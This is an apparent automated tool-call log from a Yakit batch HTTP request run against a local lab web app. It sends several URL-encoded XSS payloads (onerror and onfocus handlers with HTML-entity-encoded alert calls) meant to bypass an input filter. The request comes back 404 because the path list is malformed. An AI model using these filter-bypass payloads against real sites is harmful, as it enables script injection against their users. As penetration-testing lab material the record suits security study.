# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_entity_bypass_batch
- **Call ID**: 3KlJIvezOopGOw1mdUnSGDeh9CX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: \n/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B\n/page?name=%26%2340%3Btest%26%2341%3B\n/page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22\n/page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B\n/page?name=%26%2340%3Btest%26%2341%3B\n/page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22\n/page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1610472425.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B\n/page?name=%26%2340%3Btest%26%2341%3B\n/page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22\n/page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 04:49:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=x%22%20onerror%3Dalert%26%2340%3...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
